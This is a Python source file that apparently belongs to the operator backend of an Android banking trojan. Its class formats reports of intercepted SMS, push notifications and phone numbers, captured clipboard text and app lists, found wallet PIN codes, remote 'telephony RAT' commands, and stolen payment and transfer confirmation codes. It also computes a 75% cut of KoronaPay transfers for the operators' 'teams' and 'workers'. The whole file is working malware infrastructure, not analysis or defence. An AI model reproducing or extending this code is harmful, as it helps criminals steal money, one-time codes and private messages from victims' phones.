from app.models.complex import *
from app.support.notifier.log_creators.core import Formatter, IpApi
from repositories.core.models import Client, Worker


class LogMessageCreator:
    def __init__(self, client: Client, worker: Worker) -> None:
        self.__client = client
        self.__worker = worker

    async def client_start(self, model: ClientStart) -> str:
        pattern = Formatter.get_pattern("client_start")
        return pattern.format(
            mandatory_info=self.__mandatory_info(), app_name=model.appName,
            device_name=model.deviceName, device_sdk=model.deviceSdk,
            ip=model.ip, geo=await IpApi.geo_of(model.ip), count_sim_cards=model.simCardCount,
            numbers=Formatter.list_to_text(model.devicePhoneNumbers),
            clip_board_text=model.clipboardText, app_names=Formatter.list_to_text(model.installedAppNames)
        )

    async def client_restart(self, model: ClientRestart) -> str:
        pattern = Formatter.get_pattern("client_restart")
        return pattern.format(
            mandatory_info=self.__mandatory_info(), app_name=model.appName,
            device_name=model.deviceName, device_sdk=model.deviceSdk,
            ip=model.ip, geo=await IpApi.geo_of(model.ip), count_sim_cards=model.simCardCount,
            numbers=Formatter.list_to_text(model.devicePhoneNumbers),
            app_names=Formatter.list_to_text(model.installedAppNames)
        )

    async def client_stop(self, model: ClientStop) -> str:
        pattern = Formatter.get_pattern("client_stop")
        return pattern.format(
            mandatory_info=self.__mandatory_info(), app_name=model.appName,
            device_name=model.deviceName, device_sdk=model.deviceSdk,
            ip=model.ip, geo=await IpApi.geo_of(model.ip)
        )

    def phone_number_interception(self, model: PhoneNumberInterception) -> str:
        pattern = Formatter.get_pattern("phone_number_interception")
        return pattern.format(mandatory_info=self.__mandatory_info(), number=model.phoneNumber)

    def sms_archive_interception(self) -> str:
        pattern = Formatter.get_pattern("sms_archive_interception")
        return pattern.format(mandatory_info=self.__mandatory_info())

    def dc_wallet_pin_code_finding(self, model: DcWalletPinCodeFinding) -> str:
        pattern = Formatter.get_pattern("dc_wallet_pin_code_finding")
        return pattern.format(mandatory_info=self.__mandatory_info(), pin_code=model.pinCode)

    def sms_interception(self, model: SmsInterception) -> str:
        pattern = Formatter.get_pattern("sms_interception")
        return pattern.format(
            default_info=self.__default_info(model),
            sender=model.sender, text=model.text
        )

    def unsuccessful_sending_sms(self, model: UnsuccessfulSendingSms) -> str:
        pattern = Formatter.get_pattern("unsuccessful_sending_sms")
        return pattern.format(
            default_info=self.__default_info(model),
            recipient=model.recipient, text=model.text
        )

    def push_interception(self, model: PushInterception) -> str:
        pattern = Formatter.get_pattern("push_interception")
        return pattern.format(
            mandatory_info=self.__mandatory_info(), package_name=model.packageName,
            title=model.title, text=model.text
        )

    def balance_receipt(self, model: BalanceReceipt) -> str:
        if model.success:
            return self.__successful_balance_receipt(model)
        else:
            return self.__unsuccessful_balance_receipt(model)

    def retry_payment(self, model: RetryPayment) -> str:
        pattern = Formatter.get_pattern("payment_retry_creation")
        return pattern.format(
            default_info=self.__default_info(model), requisites=model.requisites,
            amount=model.amount
        )

    def execution_telephony_rat_command(self, model: ExecutionTelephonyRatCommand) -> str:
        filename = "successful_execution_telephony_rat_command" if model.success \
            else "unsuccessful_execution_telephony_rat_command"
        pattern = Formatter.get_pattern(filename)
        return pattern.format(
            default_info=self.__default_info(model),
            command=model.commandText
        )

    def sim_payment_confirmation_code_receipt(
            self,
            model: SimPaymentConfirmationCodeReceipt
    ) -> str:
        pattern = Formatter.get_pattern("sim_payment_confirmation_code_receipt")
        return pattern.format(
            default_info=self.__default_info(model),
            code=model.code, sms_text=model.smsText
        )

    def sim_payment_completion(self, model: SimPaymentCompletion) -> str:
        pattern = Formatter.get_pattern("sim_payment_completion")
        return pattern.format(
            default_info=self.__default_info(model),
            sim_operator=model.simOperator, amount=model.amount
        )

    def sim_transfer_confirmation_code_receipt(
            self,
            model: SimTransferConfirmationCodeReceipt
    ) -> str:
        pattern = Formatter.get_pattern("sim_transfer_confirmation_code_receipt")
        return pattern.format(
            default_info=self.__default_info(model), code=model.code,
            operator_phone_number=model.operatorPhoneNumber,
            sms_text=model.smsText
        )

    def korona_pay_transfer_completion(self, model: KoronaPayTransferCompletion) -> str:
        withdrawal_percentage = 0.75
        converted_amount = int(model.amount * withdrawal_percentage)
        pattern = Formatter.get_pattern("korona_pay_transfer_completion")
        return pattern.format(
            default_info=self.__default_info(model),
            amount=converted_amount
        )

    def __successful_balance_receipt(self, model: BalanceReceipt) -> str:
        pattern = Formatter.get_pattern("successful_balance_receipt")
        return pattern.format(
            default_info=self.__default_info(model), balance=model.amount,
            count_cards=model.cardCount, details=model.details
        )

    def __unsuccessful_balance_receipt(self, model: BalanceReceipt) -> str:
        pattern = Formatter.get_pattern("unsuccessful_balance_receipt")
        return pattern.format(
            default_info=self.__default_info(model),
            error=model.error, details=model.details
        )

    def __mandatory_info(self) -> str:
        pattern = Formatter.get_pattern("mandatory_info")
        return pattern.format(
            client_id=self.__client.id, version=self.__client.build_version,
            team_name=self.__worker.team_name,
            country=Formatter.add_flag_to_country(self.__client.country_name),
            worker=Formatter.create_worker_info_line(self.__worker)
        )

    def __default_info(self, model: DefaultClientInfo) -> str:
        pattern = Formatter.get_pattern("default_info")
        sim_slot_id = Formatter.create_sim_slot_id(model.simSlotIndex)
        return pattern.format(
            client_id=model.clientId, version=model.buildVersion,
            team_name=self.__worker.team_name, country=Formatter.add_flag_to_country(self.__client.country_name),
            worker=Formatter.create_worker_info_line(self.__worker), sim_slot_id=sim_slot_id
        )
